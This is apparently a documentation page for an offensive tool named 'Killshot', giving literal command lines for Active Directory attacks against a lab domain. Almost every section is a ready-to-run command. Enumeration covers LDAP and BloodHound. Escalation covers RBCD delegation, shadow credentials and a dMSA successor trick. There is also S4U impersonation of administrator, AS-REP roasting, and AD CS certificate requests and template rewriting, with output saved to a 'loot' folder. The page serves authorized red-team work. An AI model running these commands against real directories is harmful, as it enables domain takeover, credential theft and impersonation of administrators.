# LDAP operator tasks

Commands are grouped by workflow. Every command is literal and parser-validated.

## [Enumerate domain users through Killshot's authenticated LDAP transport — ldap-users](../modules/killshot/ldap-users.md)

Enumerate domain users through Killshot's authenticated LDAP transport.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M ldap-users execute
```

## [Run a named low-privilege NetExec LDAP module through Killshot — ldap-module](../modules/killshot/ldap-module.md)

Run a named low-privilege NetExec LDAP module through Killshot.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -M ldap-module execute --set name=whoami
```

## [Collect AD graph data client-side through Killshot/BloodHound.py — bloodhound-collect](../modules/killshot/bloodhound-collect.md)

Collect AD graph data client-side through Killshot/BloodHound.py.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M bloodhound-collect execute --set dc=dc01.lab.example --set out='./loot'
```

## [Enumerate writable AD objects through Killshot/BloodyAD — ad-writable](../modules/killshot/ad-writable.md)

Enumerate writable AD objects through Killshot/BloodyAD.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-writable execute
```

## [One-shot comprehensive read-only AD object profile through Killshot/BloodyAD — ad-profile](../modules/killshot/ad-profile.md)

One-shot comprehensive read-only AD object profile through Killshot/BloodyAD.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-profile execute --set target=svc_web
```

## [Discover and profile all trusted-domain objects in the current AD domain — ad-trusts](../modules/killshot/ad-trusts.md)

Discover and profile all trusted-domain objects in the current AD domain.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-trusts execute
```

## [Read, set, or delete selected AD object attributes through Killshot/BloodyAD — ad-object](../modules/killshot/ad-object.md)

Read, set, or delete selected AD object attributes through Killshot/BloodyAD.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-object execute --set target=svc_web
```

### Read mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-object execute --set target=svc_web --set mode=read
```

### Children mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-object execute --set target=svc_web --set mode=children --set otype=user --set direct=true
```

### Set mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-object execute --set target=svc_web --set mode=set --set attr=description --set value='authorized lab test'
```

### Delete mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-object execute --set target=svc_web --set mode=delete --set attr=description
```

## [Add or remove an authorized RBCD delegation through Killshot/BloodyAD — ad-rbcd](../modules/killshot/ad-rbcd.md)

Add or remove an authorized RBCD delegation through Killshot/BloodyAD.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-rbcd execute --set mode=add --set target=svc_web --set service=KILLSHOT$
```

## [Add a shadow credential to an authorized AD object through Killshot/BloodyAD — ad-shadow](../modules/killshot/ad-shadow.md)

Add a shadow credential to an authorized AD object through Killshot/BloodyAD.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-shadow execute --set target=svc_web --set out='./loot'
```

### Remove mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-shadow execute --set target=svc_web --set mode=remove
```

## [Create an authorized dMSA successor in a delegated OU — ad-badsuccessor](../modules/killshot/ad-badsuccessor.md)

Create an authorized dMSA successor in a delegated OU.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-badsuccessor execute --set dmsa=ksdmsa --set target=svc_web --set ou='OU=Lab,DC=LAB,DC=EXAMPLE'
```

### Remove mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M ad-badsuccessor execute --set dmsa=ksdmsa --set mode=remove
```

## [Request an S4U service ticket through Killshot/Impacket — kerberos-s4u](../modules/killshot/kerberos-s4u.md)

Request an S4U service ticket through Killshot/Impacket.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M kerberos-s4u execute --set spn=cifs/server.lab.example --set impersonate=administrator --set out='./loot'
```

### DMSA delegation

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M kerberos-s4u execute --set impersonate=administrator --set out='./loot' --set dmsa=true
```

## [Request AS-REP roast material through Killshot/Impacket — kerberos-asrep](../modules/killshot/kerberos-asrep.md)

Request AS-REP roast material through Killshot/Impacket.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M kerberos-asrep execute --set users='./users.txt' --set out='./loot'
```

## [Request an AD CS certificate through Killshot/Certipy — adcs-request](../modules/killshot/adcs-request.md)

Request an AD CS certificate through Killshot/Certipy.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M adcs-request execute --set ca=LAB-CA --set ca_host=ca01.lab.example --set ca_ip=192.0.2.11 --set template=User --set upn=labuser@lab.example --set out='./loot'
```

## [Authenticate an AD CS PFX through Killshot/Certipy — adcs-auth](../modules/killshot/adcs-auth.md)

Authenticate an AD CS PFX through Killshot/Certipy.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M adcs-auth execute --set pfx='./labuser.pfx'
```

## [Back up, configure, or restore an AD CS template through Killshot/Certipy — adcs-template](../modules/killshot/adcs-template.md)

Back up, configure, or restore an AD CS template through Killshot/Certipy.

### Execute workflow

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M adcs-template execute --set template=User --set mode=save --set file='./template.json'
```

### Save mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M adcs-template execute --set template=User --set mode=save --set file='./template.json'
```

### Write Default mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M adcs-template execute --set template=User --set mode=write-default --set file='./template.json'
```

### Restore mode

```bash
killshot smb 192.0.2.10 -u labuser -p 'ExamplePassword1!' -d LAB.EXAMPLE -M adcs-template execute --set template=User --set mode=restore --set file='./template.json'
```
